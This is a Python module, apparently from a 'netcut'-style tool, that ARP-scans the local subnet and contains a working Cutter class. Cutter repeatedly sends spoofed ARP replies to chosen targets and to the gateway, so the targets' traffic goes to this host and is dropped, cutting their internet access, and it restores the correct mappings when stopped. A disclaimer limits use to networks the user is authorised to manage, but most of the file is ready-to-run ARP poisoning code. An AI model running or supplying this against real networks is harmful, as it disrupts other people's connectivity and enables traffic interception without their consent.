"""Core network operations: discovery, ARP poisoning (cut) and restoration.

All operations are constrained to the local subnet. This module is meant for
administering a network you own or are explicitly authorized to manage.
"""

from __future__ import annotations

import ipaddress
import socket
import threading
import time
from dataclasses import dataclass, field
from typing import Optional

import psutil

# Silence scapy's import-time chatter before importing it.
import logging
logging.getLogger("scapy.runtime").setLevel(logging.ERROR)

from scapy.all import (  # noqa: E402
    ARP,
    Ether,
    conf,
    get_if_addr,
    get_if_hwaddr,
    sendp,
    srp,
)

BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"


def is_elevated() -> bool:
    """True if the current process has admin/root rights (needed for raw sends)."""
    try:
        import ctypes
        return bool(ctypes.windll.shell32.IsUserAnAdmin())  # type: ignore[attr-defined]
    except Exception:
        try:
            import os
            return os.geteuid() == 0  # type: ignore[attr-defined]
        except Exception:
            return False


@dataclass
class NetworkInfo:
    """Resolved information about the local network and the interface in use."""

    iface: str
    my_ip: str
    my_mac: str
    netmask: str
    gateway_ip: str
    cidr: str
    gateway_mac: Optional[str] = None


@dataclass
class Device:
    ip: str
    mac: str
    vendor: str = ""

    def __str__(self) -> str:  # pragma: no cover - display helper
        v = f"  ({self.vendor})" if self.vendor else ""
        return f"{self.ip:<16} {self.mac}{v}"


# --------------------------------------------------------------------------- #
# Discovery / environment
# --------------------------------------------------------------------------- #


def _netmask_for_ip(ip: str) -> Optional[str]:
    """Find the IPv4 netmask of whichever interface owns ``ip`` (psutil)."""
    for addrs in psutil.net_if_addrs().values():
        for a in addrs:
            if a.family == socket.AF_INET and a.address == ip:
                return a.netmask
    return None


def resolve_network(
    iface: Optional[str] = None,
    gateway: Optional[str] = None,
    cidr: Optional[str] = None,
) -> NetworkInfo:
    """Gather interface / gateway / subnet details, allowing manual overrides."""
    iface = iface or conf.iface
    try:
        my_ip = get_if_addr(iface)
    except Exception as exc:  # pragma: no cover - platform dependent
        raise RuntimeError(f"Could not read IP for interface {iface!r}: {exc}")

    if not my_ip or my_ip == "0.0.0.0":
        raise RuntimeError(
            f"Interface {iface!r} has no usable IPv4 address. "
            "Pass --iface to pick the right one (see `netcut ifaces`)."
        )

    try:
        my_mac = get_if_hwaddr(iface)
    except Exception as exc:  # pragma: no cover
        raise RuntimeError(f"Could not read MAC for interface {iface!r}: {exc}")

    if gateway is None:
        # scapy route table: (iface, src, gateway) for the default route.
        gateway = conf.route.route("0.0.0.0")[2]
    if not gateway or gateway == "0.0.0.0":
        raise RuntimeError(
            "Could not determine the default gateway. Pass --gateway explicitly."
        )

    netmask = _netmask_for_ip(my_ip) or "255.255.255.0"

    if cidr is None:
        net = ipaddress.ip_network(f"{my_ip}/{netmask}", strict=False)
        cidr = str(net)

    return NetworkInfo(
        iface=_iface_name(iface),
        my_ip=my_ip,
        my_mac=my_mac,
        netmask=netmask,
        gateway_ip=gateway,
        cidr=cidr,
    )


def _iface_name(iface) -> str:
    """Coerce a scapy interface (object or string) to a usable name string.

    ``conf.iface`` is a ``NetworkInterface`` object on Windows, which is not
    JSON-serializable; scapy accepts its device name string just as well.
    """
    if isinstance(iface, str):
        return iface
    for attr in ("network_name", "pcap_name", "name"):
        val = getattr(iface, attr, None)
        if val:
            return str(val)
    return str(iface)


def _vendor_lookup(mac: str) -> str:
    """Best-effort OUI vendor lookup using scapy's bundled manufacturer DB."""
    try:
        return conf.manufdb._get_manuf(mac)  # type: ignore[attr-defined]
    except Exception:
        return ""


def scan(net: NetworkInfo, timeout: float = 3.0, retries: int = 1) -> list[Device]:
    """ARP-scan the local subnet and return the devices that answered."""
    pkt = Ether(dst=BROADCAST_MAC) / ARP(pdst=net.cidr)
    answered, _ = srp(pkt, timeout=timeout, retry=retries, iface=net.iface, verbose=0)

    seen: dict[str, Device] = {}
    for _, reply in answered:
        ip, mac = reply.psrc, reply.hwsrc
        if ip not in seen:
            seen[ip] = Device(ip=ip, mac=mac, vendor=_vendor_lookup(mac))
    return sorted(seen.values(), key=lambda d: tuple(int(o) for o in d.ip.split(".")))


def get_mac(ip: str, net: NetworkInfo, timeout: float = 3.0, retries: int = 3) -> Optional[str]:
    """Resolve a single IP to its MAC address via ARP."""
    pkt = Ether(dst=BROADCAST_MAC) / ARP(pdst=ip)
    answered, _ = srp(pkt, timeout=timeout, retry=retries, iface=net.iface, verbose=0)
    for _, reply in answered:
        return reply.hwsrc
    return None


def in_subnet(ip: str, net: NetworkInfo) -> bool:
    try:
        return ipaddress.ip_address(ip) in ipaddress.ip_network(net.cidr, strict=False)
    except ValueError:
        return False


# --------------------------------------------------------------------------- #
# Cut / restore
# --------------------------------------------------------------------------- #


def _send_spoof(target_ip: str, target_mac: str, spoof_ip: str,
                our_mac: str, iface: str) -> None:
    """Tell ``target`` that ``spoof_ip`` lives at *our* MAC (ARP reply, op=2).

    Sent at layer 2 (``sendp``) with an explicit Ethernet header so the frame is
    unicast straight to the target's NIC. Scapy's L3 ``send`` does not set the
    Ethernet destination reliably on Windows/Npcap, so the poison often never
    arrives — ``sendp`` fixes that.
    """
    sendp(
        Ether(src=our_mac, dst=target_mac)
        / ARP(op=2, psrc=spoof_ip, hwsrc=our_mac, pdst=target_ip, hwdst=target_mac),
        iface=iface,
        verbose=0,
    )


def _send_restore(
    dest_ip: str, dest_mac: str, source_ip: str, source_mac: str,
    our_mac: str, iface: str, count: int = 5
) -> None:
    """Re-advertise the correct ``source_ip -> source_mac`` mapping to ``dest``."""
    sendp(
        Ether(src=our_mac, dst=dest_mac)
        / ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip, hwsrc=source_mac),
        iface=iface,
        count=count,
        verbose=0,
    )


@dataclass
class _Target:
    ip: str
    mac: str


class Cutter:
    """Manages ARP poisoning for one or more targets on the local subnet.

    While running, each target's ARP cache is poisoned so its gateway entry
    points at this host, which does not forward the traffic — so the target
    loses internet access. The gateway is likewise poisoned for the return
    path. On stop (or context exit) the correct ARP mappings are restored.
    """

    def __init__(self, net: NetworkInfo, interval: float = 2.0):
        if net.gateway_mac is None:
            raise ValueError("NetworkInfo.gateway_mac must be resolved before cutting.")
        self.net = net
        self.interval = interval
        self._targets: dict[str, _Target] = {}
        self._lock = threading.Lock()
        self._thread: Optional[threading.Thread] = None
        self._stop = threading.Event()

    # -- target management -------------------------------------------------- #

    def add(self, ip: str, mac: str) -> None:
        with self._lock:
            self._targets[ip] = _Target(ip=ip, mac=mac)

    def remove(self, ip: str) -> None:
        with self._lock:
            self._targets.pop(ip, None)

    @property
    def targets(self) -> list[_Target]:
        with self._lock:
            return list(self._targets.values())

    # -- lifecycle ---------------------------------------------------------- #

    def start(self) -> None:
        if self._thread and self._thread.is_alive():
            return
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()

    def _run(self) -> None:
        while not self._stop.is_set():
            for t in self.targets:
                # Target thinks we are the gateway.
                _send_spoof(t.ip, t.mac, self.net.gateway_ip,
                            self.net.my_mac, self.net.iface)
                # Gateway thinks we are the target.
                _send_spoof(
                    self.net.gateway_ip, self.net.gateway_mac, t.ip,  # type: ignore[arg-type]
                    self.net.my_mac, self.net.iface,
                )
            self._stop.wait(self.interval)

    def stop(self) -> None:
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=self.interval + 2)
        self.restore_all()

    def restore_all(self) -> None:
        for t in self.targets:
            _send_restore(
                t.ip, t.mac, self.net.gateway_ip, self.net.gateway_mac,  # type: ignore[arg-type]
                self.net.my_mac, self.net.iface,
            )
            _send_restore(
                self.net.gateway_ip, self.net.gateway_mac, t.ip, t.mac,  # type: ignore[arg-type]
                self.net.my_mac, self.net.iface,
            )

    # -- context manager ---------------------------------------------------- #

    def __enter__(self) -> "Cutter":
        self.start()
        return self

    def __exit__(self, *exc) -> None:
        self.stop()
